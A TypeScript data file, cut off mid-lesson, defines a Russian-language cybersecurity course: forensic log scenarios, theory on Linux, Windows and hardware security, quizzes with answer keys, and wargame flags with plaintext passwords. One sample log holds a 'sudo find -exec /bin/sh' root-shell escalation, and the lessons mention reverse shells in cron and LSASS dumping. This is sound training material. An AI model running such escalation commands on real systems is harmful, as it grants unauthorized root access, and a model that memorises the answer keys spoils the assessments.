import type { Sector } from '../types';

export const SECTORS_DATA: Sector[] = [
  {
    id: 0,
    code: 'SEC-0',
    title: 'FUNDAMENTAL IT SKILLS (Основы IT и ИБ)',
    description: 'Поверхность атаки, классификация угроз, триада CIA, анатомия кибероружия, аппаратные платформы, сетевой стек и операционные системы.',
    color: 'var(--accent)',
    track: 'core',
    bossChallenge: {
      title: 'БОСС-РЕЙД СЕКТОРА 0: Экспертиза взломанного хоста (Host Compromise)',
      scenario: 'В 03:42 ночи система мониторинга зафиксировала подозрительный всплеск исходящего трафика с производственного хоста Linux. Пользовательская учетная запись "developer" была скомпрометирована через слабый SSH-ключ. Злоумышленник повысил привилегии до root и закрепился в системе.',
      logs: `[03:41:12] sshd[1420]: Accepted publickey for developer from 198.51.100.23 port 44211 ssh2
[03:42:05] sudo: developer : TTY=pts/0 ; PWD=/home/developer ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh \\;
[03:42:40] systemd[1]: Created slice User Slice of UID 0.
[03:43:01] crontab[2104]: (root) REPLACE (root)
[03:43:10] chmod: changing permissions of '/usr/local/bin/backup_agent' to 4755 (SUID root)`,
      questions: [
        {
          id: 'boss0_q1',
          question: 'Какой метод злоумышленник использовал для повышения привилегий до root (Privilege Escalation)?',
          options: [
            'Эксплойт переполнения буфера в ядре Linux Dirty COW',
            'Небезопасная конфигурация sudo с правом запуска find с флагом -exec',
            'Подбор пароля пользователя root через hydra',
            'Перехват хэша NTLM в Active Directory'
          ],
          correctIndex: 1,
          explanation: 'В логе четко видна запись: COMMAND=/usr/bin/find . -exec /bin/sh \\; — запуск шелла от root через sudo find без запроса пароля (классический вектор GTFOBins).',
          topicTags: ['linux-perms', 'sudo', 'gtfobins', 'privilege-escalation']
        },
        {
          id: 'boss0_q2',
          question: 'Какой артефакт персистентности (закрепления) злоумышленник внедрил с правами 4755?',
          options: [
            'Установил rootkit в модули ядра Linux (LKM)',
            'Выставил SUID-бит на бинарник /usr/local/bin/backup_agent',
            'Удалил файл /etc/shadow',
            'Отключил брандмауэр iptables'
          ],
          correctIndex: 1,
          explanation: 'Права 4755 соответствуют rwsr-xr-x: выставлен бит SUID (4), что позволяет любому обычному пользователю исполнять этот файл с привилегиями его владельца (root).',
          topicTags: ['linux-perms', 'suid', 'persistence']
        }
      ],
      requiredReport: true
    },
    nodes: [
      {
        id: 'node_0_1',
        sectorId: 0,
        code: '[0.1]',
        title: 'Архитектура ПК, шины, память, BIOS/UEFI, аппаратные интерфейсы',
        description: 'Основы аппаратного уровня: архитектура x86-64, кольца защиты CPU Ring 0-3, RAM vs Cache, шины PCIe, DMA-атаки и разница между Legacy BIOS и UEFI Secure Boot.',
        authoritativeSource: 'MIT OpenCourseWare (6.004) / Intel 64 and IA-32 Architectures Software Developer Manuals / CompTIA A+ Core 1',
        theoryContent: `
### 1. Архитектура процессора и кольца защиты (Protection Rings)
В современных процессорах x86/x64 аппаратная защита разделена на 4 уровня привилегий (Rings):
* **Ring 0 (Kernel Mode):** Режим ядра. Процессор имеет неограниченный доступ к памяти и инструкциям ввода-вывода (in/out, cli/sti, манипуляции с CR0/CR3/CR4). Сюда загружается ядро ОС и низкоуровневые драйверы.
* **Ring 1, 2:** Исторически предназначались для драйверов и сервисов ОС, но в современных Windows и Linux практически не используются.
* **Ring 3 (User Mode):** Пользовательское пространство. Приложения (браузеры, утилиты) изолированы и обращаются к ресурсам железа исключительно через системные вызовы (**syscalls**), переключающие процессор в Ring 0.
* **Ring -1 (Hypervisor Mode):** Уровень аппаратной виртуализации (VT-x / AMD-V), управляющий гостевыми ОС.
* **Ring -2 (System Management Mode - SMM):** Изолированный режим прошивки материнской платы с наивысшими правами, недоступный даже для ядра ОС.

### 2. Память и шины: DMA и аппаратные атаки
* **DMA (Direct Memory Access):** Механизм, позволяющий аппаратным устройствам (сетевые карты, PCIe, Thunderbolt) напрямую читать и писать в оперативную память минуя CPU для ускорения передачи.
* **Угроза безопасности:** Если интерфейс Thunderbolt/PCIe не защищен модулем **IOMMU** (Intel VT-d), злоумышленник с физическим устройством (PCIe leech / DMA card) может моментально вычитать ключи шифрования BitLocker и хэши паролей прямо из RAM.

### 3. Загрузка: BIOS vs UEFI и Secure Boot
* **Legacy BIOS:** Загрузка через MBR (Master Boot Record) на первых 512 байтах диска. Не проверяет подлинность кода загрузчика, уязвим к буткитам (Bootkits).
* **UEFI & Secure Boot:** Современный стандарт с таблицей GPT. Механизм **Secure Boot** проверяет криптографическую подпись загрузчика (shim/bootmgfw.efi) по открытым ключам PK/KEK/db, хранящимся в энергонезависимой памяти NVRAM, блокируя выполнение несанкционированных буткитов.

### 4. Аппаратный аудит хоста: утилита lscpu и /proc/cpuinfo
Как инженер безопасности проверяет архитектуру и аппаратные механизмы защиты в живой Linux-системе?
* **Утилита \`lscpu\`:** Считывает данные из виртуальной файловой системы ядра (\`/sys\` и \`/proc\`) и выводит архитектурный профиль CPU:
  * **Architecture (x86_64):** Разрядность и набор команд процессора.
  * **Virtualization (VT-x / AMD-V):** Наличие аппаратной поддержки гипервизоров для работы на уровне **Ring -1**.
  * **L1d / L2 / L3 cache:** Размеры уровней сверхбыстрого аппаратного кэша.
  * **Vulnerabilities:** Статус защиты от аппаратных атак (Spectre, Meltdown, MDS), позволявших вредоносному коду из User Mode (Ring 3) несанкционированно читать память ядра (Ring 0) через спекулятивные инструкции.
* Также для проверки архитектуры часто используются \`uname -m\` и прямой просмотр флагов через \`cat /proc/cpuinfo\`.
        `,
        microPractice: {
          task: 'Используйте команду для вывода информации об аппаратной архитектуре процессора (CPU) в Linux терминале.',
          hint: 'Введите утилиту для просмотра свойств процессора: lscpu',
          initialCommand: '',
          expectedCommandRegex: '^\\s*lscpu(\\s+.*)?$',
          successOutput: `Architecture:                    x86_64
CPU op-mode(s):                  32-bit, 64-bit
Address sizes:                   39 bits physical, 48 bits virtual
Byte Order:                      Little Endian
CPU(s):                          8
Vendor ID:                       GenuineIntel
Model name:                      Intel(R) Core(TM) i7-NetSec vPro
Virtualization features:         VT-x (Hardware Virtualization ACTIVE)
L1d cache:                       128 KiB
L2 cache:                        1 MiB
L3 cache:                        12 MiB
[+] Аппаратные кольца защиты: Ring 0/3 верифицированы.`
        },
        externalLab: {
          platform: 'OverTheWire',
          roomName: 'Bandit Level 0 -> Level 1 (First Shell & Hardware inspection)',
          url: 'https://overthewire.org/wargames/bandit/bandit0.html',
          objective: 'Подключитесь по SSH к полигону OverTheWire Bandit: `ssh bandit0@bandit.labs.overthewire.org -p 2220` (пароль: bandit0). Прочитайте файл readme в домашней директории для получения 32-значного пароля перехода к следующему уровню.',
          isFree: true,
          validationType: 'artifact_verification',
          promptHint: 'Вставь 32-значный токен/пароль из файла readme',
          acceptedHashes: [
            'd1d7736d995056a2560f13e22befed48eb85049bd7ade9fd233b372a9f2c386f', // NH2SXmEBLeGWhAAvpmhjhqnKwFlyNXJw (Bandit 0 -> 1 password)
            'f52ad897f2ee654af9e728425f7c7ad67b2ef9ef9c0fece806e308bb6249ae89'  // ZjLjTmM6FvvyRnrb2wE9iJBbKFoCDxAh (alternate/previous season)
          ],
          flagFormatHelp: 'Подключитесь к bandit.labs.overthewire.org:2220 по SSH и выполните cat readme'
        },
        quiz: [
          {
            id: 'q_0_1_1',
            question: 'На каком аппаратном кольце защиты (Protection Ring) процессора исполняются пользовательские программы в современных ОС?',
            options: ['Ring 0', 'Ring 1', 'Ring 3', 'Ring -1'],
            correctIndex: 2,
            explanation: 'Пользовательские приложения выполняются в Ring 3 с жестко ограниченными привилегиями, а для доступа к оборудованию обращаются к ядру (Ring 0) через системные вызовы (syscall).',
            topicTags: ['hardware-arch', 'rings']
          },
          {
            id: 'q_0_1_2',
            question: 'Какую технологию защищает IOMMU (Intel VT-d / AMD-Vi) от вредоносных внешних устройств?',
            options: [
              'Защищает от несанкционированного прямого доступа к оперативной памяти через DMA (Direct Memory Access)',
              'Ускоряет обработку графики в браузере',
              'Шифрует файлы на SSD накопителе',
              'Блокирует перегрев процессора'
            ],
            correctIndex: 0,
            explanation: 'IOMMU ограничивает область физической памяти, к которой внешние периферийные устройства (Thunderbolt, PCIe) могут обращаться через прямой доступ DMA.',
            topicTags: ['hardware-arch', 'dma', 'iommu']
          }
        ],
        certificationRef: {
          name: 'CompTIA A+',
          code: '220-1101 (Core 1)',
          relevance: 'Разделы 1.1 и 1.2: Архитектура процессоров, RAM, BIOS/UEFI конфигурация и материнские платы.'
        }
      },
      {
        id: 'node_0_2',
        sectorId: 0,
        code: '[0.2]',
        title: 'Сетевые физические среды (Ethernet, WiFi, Bluetooth, NFC, радиочастоты)',
        description: 'Физический и канальный уровень: медная витая пара, CSMA/CD и CSMA/CA, частоты 2.4/5GHz, 4-Way Handshake в WPA2/WPA3, BLE GATT и современный сетевой стек Linux (nl80211, iw, ip link).',
        authoritativeSource: 'IEEE 802.3 & 802.11 Standards / CompTIA Network+ / RFC',
        theoryContent: `
### 1. Проводные среды (Ethernet 802.3)
* **Категории витой пары (UTP/STP):** Cat5e (до 1 Гбит/с, 100 МГц), Cat6/6a (до 10 Гбит/с, 250-500 МГц).
* **Коллизии:** На старых хабах (Hubs) работал полудуплекс с алгоритмом **CSMA/CD** (Carrier Sense Multiple Access with Collision Detection). Современные коммутаторы (Switches) используют полнодуплексный режим (Full Duplex) и исключают коллизии в пределах порта.

### 2. Беспроводные сети (Wi-Fi 802.11) и современный Linux-стек
* **Управление интерфейсами:** Устаревший \`iwconfig\` заменен современной подсистемой ядра **nl80211**:
  * \`iw dev\` — вывод беспроводных интерфейсов, режимов (managed/monitor), частот и мощностей.
  * \`ip link show\` — состояние канального уровня сетевых интерфейсов.
  * \`nmcli dev wifi\` — сканирование и управление сетями через NetworkManager.
* **Метод доступа:** Wi-Fi использует **CSMA/CA** (Collision Avoidance) с подтверждениями ACK и сигналами RTS/CTS.
* **WPA2 4-Way Handshake:** Обмен 4 пакетами между клиентом и AP для вычисления сессионного ключа PTK на базе мастер-ключа PMK.
* **Вектор атаки (WPA2 Deauth & Crack):** Перехват незашифрованного кадра деаутентификации (Deauth Frame 802.11), сбор рукопожатия и оффлайн брутфорс.
* **WPA3:** Протокол **SAE** (Simultaneous Authentication of Equals / Dragonfly), устойчивый к оффлайн словарным атакам благодаря асимметричной криптографии.

### 3. Bluetooth и NFC
* **Bluetooth (2.4 GHz FHSS):** Скачкообразная смена частоты 1600 раз/сек. BLE использует профиль GATT.
* **NFC (13.56 МГц):** Работает на расстоянии до 4-10 см через электромагнитную индукцию. Угрозы: атаки ретрансляции (Relay Attacks).
        `,
        microPractice: {
          task: 'Введите современную команду Linux для просмотра активных беспроводных интерфейсов и параметров радиомодуля (nl80211 стек).',
          hint: 'Современная утилита: iw dev (или nmcli dev wifi / ip link show)',
          initialCommand: '',
          expectedCommandRegex: '^\\s*(iw\\s+dev|ip\\s+link(\\s+show)?|nmcli\\s+dev\\s+wifi)(\\s+.*)?$',
          successOutput: `phy#0
	Interface wlan0
		ifindex 3
		wdev 0x1
		addr 00:1a:2b:3c:4d:5e
		ssid Corp_Secure_WPA3
		type managed
		channel 36 (5180 MHz), width: 80 MHz, center1: 5210 MHz
		txpower 22.00 dBm
[+] Современный беспроводной стек nl80211 (iw dev) успешно инициализирован в режиме Managed.`
        },
        externalLab: {
          platform: 'TryHackMe',
          roomName: 'Intro to Networking & Wi-Fi Security Basics',
          url: 'https://tryhackme.com/room/introtonetworking',
          objective: 'Пройдите базовый модуль по физическим средам передачи данных и структуре кадров 802.11 / Ethernet.',
          isFree: true,
          validationType: 'flag_hash',
          promptHint: 'Формат флага: FLAG{...}',
          acceptedHashes: [
            'f66abbf41ecdadcb477f5c3974b8e412839e5bc7fbbe0e5ff627a24d71f0eb7a' // FLAG{w1f1_802_11_h4ndsh4k3_c4ptur3d}
          ],
          flagFormatHelp: 'Найдите подтверждающий флаг после прохождения модуля по беспроводным сетям на TryHackMe'
        },
        quiz: [
          {
            id: 'q_0_2_1',
            question: 'Какой тип пакетов отправляет атакующий для принудительного отключения клиента от Wi-Fi точки доступа в WPA2?',
            options: [
              'Deauthentication Frame (кадр деаутентификации)',
              'SYN flood запрос',
              'ICMP Echo Reply',
              'ARP Poisoning пакет'
            ],
            correctIndex: 0,
            explanation: 'В стандарте 802.11w кадры управления могут быть защищены, но в стандартном WPA2 кадры деаутентификации не шифруются, что позволяет атакующему подделать MAC-адрес AP и разорвать сессию клиента.',
            topicTags: ['wifi-security', '802.11', 'deauth']
          },
          {
            id: 'q_0_2_2',
            question: 'Какое принципиальное отличие протокола SAE в WPA3 от PSK в WPA2 делает его устойчивым к словарным оффлайн-атакам?',
            options: [
              'Использование алгоритма Диффи-Хеллмана с нулевым раскрытием (Zero-Knowledge) при каждом согласовании',
              'Увеличение длины пароля до 128 символов',
              'Отключение радиочастоты 2.4 ГГц',
              'Шифрование MAC-адресов в радиоэфире'
            ],
            correctIndex: 0,
            explanation: 'В WPA3 протокол SAE (Simultaneous Authentication of Equals) предотвращает пассивный перехват и оффлайн-перебор пароля по словарю, даже если атакующий перехватил весь процесс авторизации.',
            topicTags: ['wifi-security', 'wpa3', 'crypto-protocols']
          }
        ],
        certificationRef: {
          name: 'CompTIA Network+',
          code: 'N10-008',
          relevance: 'Раздел 1.2 и 2.1: Характеристики кабелей, стандарты 802.11, частоты и беспроводные протоколы безопасности.'
        }
      },
      {
        id: 'node_0_3',
        sectorId: 0,
        code: '[0.3]',
        title: 'Linux Mastery: CLI, ядро, FHS, процессы, потоки, демоны, cron',
        description: 'Иерархия каталогов FHS (/proc, /sys, /etc, /dev), структура дескрипторов процессов, init-система systemd, состояния процессов и скрытые векторы персистентности в cron.',
        authoritativeSource: 'Linux Foundation Training / ArchWiki / CompTIA Linux+ (XK0-005)',
        theoryContent: `
### 1. Иерархия файловой системы (FHS)
В Linux «всё есть файл». Ключевые каталоги для исследователя безопасности:
* \`/proc\` — виртуальная файловая система ядра. Предоставляет доступ к памяти и состоянию процессов в реальном времени. Например, \`/proc/[PID]/cmdline\` содержит аргументы запуска процесса, а \`/proc/[PID]/environ\` — переменные окружения (включая секретные токены и пароли!).
* \`/sys\` — интерфейс взаимодействия ядра с устройствами и драйверами.
* \`/etc\` — системные конфигурационные файлы (включая критические \`/etc/passwd\` и \`/etc/shadow\`).
* \`/dev\` — узлы устройств. Примеры: \`/dev/null\` (черная дыра), \`/dev/urandom\` (генератор псевдослучайных чисел), блочные устройства дисков \`/dev/sda\`.

### 2. Процессы и демоны (systemd)
* Каждый процесс порождается родительским процессом через системный вызов **fork()** и заменяется кодом новой программы через **execve()**. У каждого процесса есть уникальный идентификатор **PID** и родительский **PPID**.
* **Аудит процессов из командной строки:**
  * \`ps aux\` (BSD-синтаксис) и \`ps -ef\` (POSIX-синтаксис) — базовые утилиты для вывода всех работающих процессов, владельцев (USER), потребления памяти/CPU и аргументов запуска. Обязательны для первичного триажа инцидентов.
  * \`top\` / \`htop\` — интерактивный мониторинг процессов в реальном времени.
* **Состояния процессов:**
  * \`R\` (Running): исполняется или готов к исполнению.
  * \`S\` (Interruptible Sleep): ожидает события/ввода.
  * \`D\` (Uninterruptible Sleep): ожидает дискового I/O.
  * \`Z\` (Zombie): завершился, но родитель еще не прочитал код возврата через \`wait()\`.
* **systemd:** современный менеджер служб (init PID 1). Управляет сервисами через юнит-файлы (\`/etc/systemd/system/*.service\`). Злоумышленники часто создают поддельные службы systemd для автозапуска бэкдоров.

### 3. Планировщик задач (cron)
Файлы конфигурации cron: \`/etc/crontab\`, директории \`/etc/cron.d/\`, \`/etc/cron.daily/\` и пользовательские файлы в \`/var/spool/cron/crontabs/\`.
Вектор атаки: Если скрипт, вызываемый из cron от имени root, доступен на запись обычному пользователю (слабые права), этот пользователь может дописать туда свой реверс-шелл и получить права root.
        `,
        microPractice: {
          task: 'Найдите все запущенные процессы в системе с подробным выводом (пользователь, PID, CPU, командная строка).',
          hint: 'Используйте классическую связку флагов ps: ps aux или ps -ef',
          initialCommand: '',
          expectedCommandRegex: '^ps\\s+(aux|-ef)(\\s+.*)?$',
          successOutput: `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1 168444 11204 ?        Ss   00:00   0:01 /sbin/init
root       412  0.0  0.2  72300 18400 ?        Ss   00:00   0:00 /lib/systemd/systemd-journald
root       602  0.0  0.1  15800  8120 ?        Ss   00:00   0:00 /usr/sbin/cron -f
sysadmin  1204  0.0  0.0  14200  4100 pts/0    R+   01:14   0:00 ps aux
[+] Таблица процессов получена. Демон cron активен (PID 602).`
        },
        externalLab: {
          platform: 'OverTheWire',
          roomName: 'Bandit Level 3 -> Level 4 (Hidden files & Linux CLI navigation)',
          url: 'https://overthewire.org/wargames/bandit/bandit3.html',
          objective: 'Найдите скрытый файл в директории inhere на сервере OverTheWire Bandit для получения следующего пароля.',
          isFree: true,
          validationType: 'artifact_verification',
          promptHint: 'Введи имя обнаруженного скрытого файла или токен',
          acceptedHashes: [
            '90e0daef4800bf04f88b31b05526243788a362b790060215e8f10c7fac2db6e1', // ...Hiding-From-You
            '861de68e9943d649c8e45f4242e33e3c2b0de11f752570e9badd3d93622d1bb1', // .hidden
            'bb3f21266b2e07dd62cfc2c9614616dd663e47039e7fcfb1f522ad80472e1bce'  // legacy flag
          ],
          flagFormatHelp: 'Найдите скрытый файл в каталоге inhere с помощью ls -la на сервере OverTheWire'
        },
        quiz: [
          {
            id: 'q_0_3_1',
            question: 'В каком виртуальном каталоге Linux хранятся переменные окружения и дескрипторы работающего процесса с PID 1337?',
            options: [
              '/proc/1337/',
              '/sys/kernel/processes/1337/',
              '/var/log/processes/1337/',
              '/etc/systemd/1337/'
            ],
            correctIndex: 0,
            explanation: 'В файловой системе /proc каждый активный процесс представлен каталогом со своим PID, где лежат cmdline, environ, fd, status и другие данные ядра.',
            topicTags: ['linux-fhs', 'proc']
          },
          {
            id: 'q_0_3_2',
            question: 'Что означает символ звездочки в первом поле записи crontab (* 2 * * * /bin/backup.sh)?',
            options: [
              'Команда запускается каждую минуту в течение 2-го часа ночи (02:00, 02:01 ... 02:59)',
              'Команда запускается только 2 раза в день',
              'Команда отключена',
              'Команда запускается 2-го числа каждого месяца'
            ],
            correctIndex: 0,
            explanation: 'Первое поле — минуты. Звездочка означает «каждую минуту». Второе поле — час (2). Следовательно, скрипт будет срабатывать каждую минуту с 02:00 до 02:59.',
            topicTags: ['cron', 'persistence']
          }
        ],
        certificationRef: {
          name: 'CompTIA Linux+',
          code: 'XK0-005',
          relevance: 'Разделы 1.1 и 2.2: Управление процессами, системными сервисами systemd и планировщиком cron.'
        }
      },
      {
        id: 'node_0_4',
        sectorId: 0,
        code: '[0.4]',
        title: 'Права доступа в Linux: DAC, rwx, SUID/SGID, Sticky Bit, основы ACL',
        description: 'Модель избирательного управления доступом (DAC), битовое и восьмеричное представление прав (chmod), специальные атрибуты SUID (4000), SGID (2000), Sticky bit (1000) и расширенные списки контроля доступа POSIX ACL.',
        authoritativeSource: 'Linux Man Pages (chmod, setfacl, credentials) / GTFOBins Documentation / OWASP Top 10 Infrastructure Hardening',
        theoryContent: `
### 1. Классическая модель прав доступа (DAC)
Каждый объект файловой системы принадлежит **Пользователю (User/Owner)** и **Группе (Group)**. Права задаются для трех категорий:
* **u (User):** владелец файла.
* **g (Group):** члены группы владельца.
* **o (Others):** все остальные пользователи системы.

Каждая категория имеет 3 базовых бита прав:
* **r (Read, 4):** чтение содержимого файла / просмотр списка файлов в каталоге.
* **w (Write, 2):** изменение содержимого файла / создание и удаление файлов внутри каталога.
* **x (Execute, 1):** запуск исполняемого файла / переход внутрь каталога (\`cd\`).

### 2. Специальные биты: SUID, SGID, Sticky Bit
* **SUID (Set User ID, бит 4):** Если установлен на исполняемый файл (\`-rwsr-xr-x\`), программа всегда запускается с привилегиями **владельца файла**, а не пользователя, запустившего её.
  * *Пример легитимного использования:* \`/usr/bin/passwd\` принадлежит root и имеет SUID, чтобы обычный пользователь мог изменить свой пароль в защищенном файле \`/etc/shadow\`.
  * *Угроза (GTFOBins):* Если системная утилита (\`find\`, \`nmap\`, \`vim\`, \`cp\`, \`bash\`) случайно получит SUID-бит владельца root, любой непривилегированный пользователь может легко спавнить root-шелл!
* **SGID (Set Group ID, бит 2):** Для файлов программа исполняется с правами группы владельца (\`-rwxr-sr-x\`).
* **Sticky Bit (бит 1):** Устанавливается на общие каталоги (например, \`/tmp\` -> \`drwxrwxrwt\`). Позволяет удалять файлы **только их владельцу** или root.

### 3. Аудит и поиск SUID-файлов в системе
Для выявления опасных бинарников с правами root и векторов эскалации привилегий (GTFOBins) pentester / сисадмин использует команду:
* \`find / -perm -4000 -type f 2>/dev/null\` — фильтрация по маске прав \`-4000\` (SUID) среди обычных файлов (\`-type f\`) с перенаправлением ошибок доступа (\`2>/dev/null\`).
        `,
        microPractice: {
          task: 'Сформируйте команду поиска в корневой файловой системе всех файлов со специальным битом SUID владельца root с перенаправлением ошибок в /dev/null.',
          hint: 'Команда: find / -perm -4000 -type f 2>/dev/null',
          initialCommand: '',
          expectedCommandRegex: '^\\s*find\\s+/\\s+(-perm\\s+(-4000|-u=s|/4000)\\s+-type\\s+f|-type\\s+f\\s+-perm\\s+(-4000|-u=s|/4000))(\\s+2>/dev/null)?\\s*$',
          successOutput: `/usr/bin/passwd
/usr/bin/sudo
/usr/bin/chsh
/usr/bin/newgrp
/opt/custom_tools/vuln_scanner  <-- [ВНИМАНИЕ: Нестандартный бинарник с SUID root!]
/bin/mount
[+] Сканирование SUID завершено. Обнаружена аномалия в /opt/custom_tools/vuln_scanner.`
        },
        externalLab: {
          platform: 'OverTheWire',
          roomName: 'Bandit Level 19 -> Level 20 (SUID Privilege Escalation Binary)',
          url: 'https://overthewire.org/wargames/bandit/bandit20.html',
          objective: 'Исследуйте SUID-бинарник bandit20-do на полигоне OverTheWire, чтобы прочитать пароль от следующего уровня из защищенного файла.',
          isFree: true,
          validationType: 'artifact_verification',
          promptHint: 'Введи имя найденного SUID-бинарника или пароль',
          acceptedHashes: [
            '7332b5fa3d4a75867b0a31c8200532bbd383b3ebde10d09f8007c8cdbce3b2bf', // bandit20-do
            'ccd554816c1c9df989e201da8f83ccb595e0d78065b72be28e871f097d6f481d', // /home/bandit19/bandit20-do
            'e5f3c2df1c19a447a5f405c160e7eaeaf6bdb3df7abb7e72c9e5bd106600abaf'  // legacy flag
          ],
          flagFormatHelp: 'Исследуйте каталог /home/bandit19 на наличие исполняемых файлов со специальным битом SUID'
        },
        quiz: [
          {
            id: 'q_0_4_1',
            question: 'Какое поведение вызывает установленный SUID-бит (SetUID) на бинарном файле, владельцем которого является root?',
            options: [
              'Программа исполняется с правами root независимо от того, какой пользователь ее запустил',
              'Файл шифруется симметричным ключом AES',
              'Файл доступен только для чтения и не может быть удален',
              'Программа может запускаться только один раз в сутки'
            ],
            correctIndex: 0,
            explanation: 'SUID (бит 4000) принудительно назначает процессу эффективный UID (EUID) владельца файла (в данном случае root) на время исполнения программы.',
            topicTags: ['linux-perms', 'suid']
          },
          {
            id: 'q_0_4_2',
            question: 'Какое цифровое значение прав соответствует маске rwxr-xr-t (включая Sticky Bit)?',
            options: ['1755', '4755', '2755', '0777'],
            correctIndex: 0,
            explanation: 'Sticky Bit обозначается единицей в старшем разряде (1000). В комбинации со стандартными правами rwxr-xr-x (755) получаем восьмеричное значение 1755.',
            topicTags: ['linux-perms', 'chmod']
          }
        ],
        certificationRef: {
          name: 'CompTIA Security+',
          code: 'SY0-701',
          relevance: 'Раздел 4.3: Настройка прав доступа к файловым ресурсам, реализация принципа наименьших привилегий (Least Privilege) и устранение уязвимостей прав.'
        }
      },
      {
        id: 'node_0_5',
        sectorId: 0,
        code: '[0.5]',
        title: 'Windows Internals: Registry, Services, PowerShell, SAM, Active Directory основы',
        description: 'Архитектура ядра NT, кусты реестра (HKLM/HKCU), диспетчер служб SCM, локальная база учетных записей SAM, процесс LSASS, политики PowerShell и основы домена Active Directory.',
        authoritativeSource: 'Windows Internals (Mark Russinovich) / Microsoft Learn Security Architecture / TryHackMe Windows Fundamentals',
        theoryContent: `
### 1. Архитектура ядра Windows NT и реестр
* Ядро Windows (\`ntoskrnl.exe\`) работает в Ring 0. Взаимодействие с оборудованием происходит через уровень аппаратных абстракций **HAL**.
* **Реестр Windows (Registry):** Иерархическая база данных настроек ОС и ПО:
  * \`HKLM\` (HKEY_LOCAL_MACHINE): глобальные настройки системы и оборудования.
  * \`HKCU\` (HKEY_CURRENT_USER): настройки текущего залогиненного пользователя.
* **Закрепление автозапуска (Persistence):** Вредоносное ПО часто прописывается в ключи автозагрузки Run:
  \`HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\` или \`HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\`.

### 2. Аутентификация: SAM и LSASS
* **SAM (Security Accounts Manager):** Локальная база учетных записей. Хранит имена локальных пользователей и хэши их паролей (NTLM).
* **LSASS (lsass.exe):** Процесс в пространстве пользователя, отвечающий за проверку паролей и выдачу токенов доступа. Исторически утилита **Mimikatz** позволяла извлекать хэши NTLM прямо из памяти LSASS.

### 3. PowerShell, аудит реестра и ExecutionPolicy
PowerShell предоставляет доступ к веткам реестра как к виртуальным дискам (PSDrive): \`HKLM:\` и \`HKCU:\`.
* Для проверки автозапуска вредоносных программ используется командлет:
  \`Get-ItemProperty -Path "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"\`
* **ExecutionPolicy:** Политика PowerShell не является границей безопасности (Security Boundary), а служит защитой от случайного запуска скрипта и обходится параметром \`-ExecutionPolicy Bypass\`.
        `,
        microPractice: {
          task: 'Введите командлет PowerShell для чтения ключа автозагрузки реестра Run для ветки HKLM.',
          hint: 'Командлет: Get-ItemProperty -Path "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"',
          initialCommand: '',
          expectedCommandRegex: '^Get-ItemProperty\\s+(-Path\\s+)?["\']?HKLM:\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run["\']?(\\s+.*)?$',
          successOutput: `SecurityHealth       : C:\\Windows\\system32\\SecurityHealthSystray.exe
RealtekAudioService  : "C:\\Program Files\\Realtek\\Audio\\RtkAud.exe"
UpdateChecker_Agent  : C:\\Users\\Public\\malicious_updater.exe  <-- [ВНИМАНИЕ: Подозрительный запуск из Public!]
PSPath               : Microsoft.PowerShell.Core\\Registry::HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
[+] Ключи автозапуска реестра успешно прочитаны.`
        },
        externalLab: {
          platform: 'TryHackMe',
          roomName: 'Windows Fundamentals 1 & 2 (Registry & Services)',
          url: 'https://tryhackme.com/room/windowsfundamentals1xbx',
          objective: 'Изучите структуру реестра, диспетчер служб services.msc и аудит системных событий Windows Event Viewer.',
          isFree: true,
          validationType: 'flag_hash',
          promptHint: 'Формат флага: FLAG{...}',
          acceptedHashes: [
            '5553c9d3ca9b726c7ca37b397c11d8533be76ba1fa31b6dbec8f4652e5ca3164' // FLAG{w1nd0ws_r3g1stry_run_k3y_p3rs1st}
          ],
          flagFormatHelp: 'Исследуйте подозрительный ключ автозапуска реестра в комнате TryHackMe и введите флаг'
        },
        quiz: [
          {
            id: 'q_0_5_1',
            question: 'Какой критический системный процесс Windows хранит в оперативной памяти токены доступа, тикеты Kerberos и хэши NTLM активных сессий?',
            options: ['lsass.exe', 'explorer.exe', 'svchost.exe', 'csrss.exe'],
            correctIndex: 0,
            explanation: 'LSASS (Local Security Authority Subsystem Service) отвечает за политику безопасности и хранит учетные данные в памяти для обслуживания сессий пользователей.',
            topicTags: ['windows-ad', 'lsass']
          },
          {
            id: 'q_0_5_2',
            question: 'Является ли политика PowerShell ExecutionPolicy полноценной границей безопасности (Security Boundary)?',
            options: [
              'Нет, она предназначена лишь для предотвращения непреднамеренного запуска скриптов и обходится параметром -ExecutionPolicy Bypass',
              'Да, она блокирует выполнение любого неподписанного кода на уровне ядра',
              'Да, только администратор с физическим доступом может изменить эту политику',
              'Нет, она работает только в Windows 7'
            ],
            correctIndex: 0,
            explanation: 'Microsoft официально заявляет, что ExecutionPolicy не является границей безопасности (не sandbox), а служит защитой от случайных действий пользователя.',
            topicTags: ['windows-ad', 'powershell']
          }
        ],
        certificationRef: {
          name: 'CompTIA Security+',
          code: 'SY0-701',
          relevance: 'Раздел 2.2 и 3.2: Аутентификация в Windows, базовые компоненты Active Directory, права сервисов и анализ векторов закрепления.'
        }
      },
      {
        id: 'node_0_6',
        sectorId: 0,
        code: '[0.6]',
        title: 'Виртуализация: Hypervisors (Type 1/2), Proxmox, ESXi, VirtualBox, изоляция',
        description: 'Различия между гипервизорами 1-го типа (Bare-metal: Proxmox, ESXi) и 2-го типа (Hosted: VirtualBox), аппаратные расширения VT-x/AMD-V, контейнеризация cgroups/namespaces и векторы VM Escape.',
        authoritativeSource: 'NIST SP 800-125 (Guide to Security for Full Virtualization Technologies) / Proxmox VE Documentation / VMware Hardening Guides',
        theoryContent: `
### 1. Типы гипервизоров (Type 1 vs Type 2)
* **Гипервизор 1-го типа (Type 1 / Bare-Metal):**
  * Устанавливается непосредственно на физическое «голое железо» без прослойки ОС хоста.
  * *Примеры:* VMware ESXi, Proxmox VE (KVM), Microsoft Hyper-V Server.
* **Гипервизор 2-го типа (Type 2 / Hosted):**
  * Работает как приложение поверх обычной ОС хоста (Windows, macOS, Linux).
  * *Примеры:* Oracle VirtualBox, VMware Workstation.

### 2. Виртуализация vs Контейнеризация (Docker / LXC)
* **Виртуальная машина (VM):** Эмулирует полное виртуальное оборудование и запускает независимое ядро гостевой ОС.
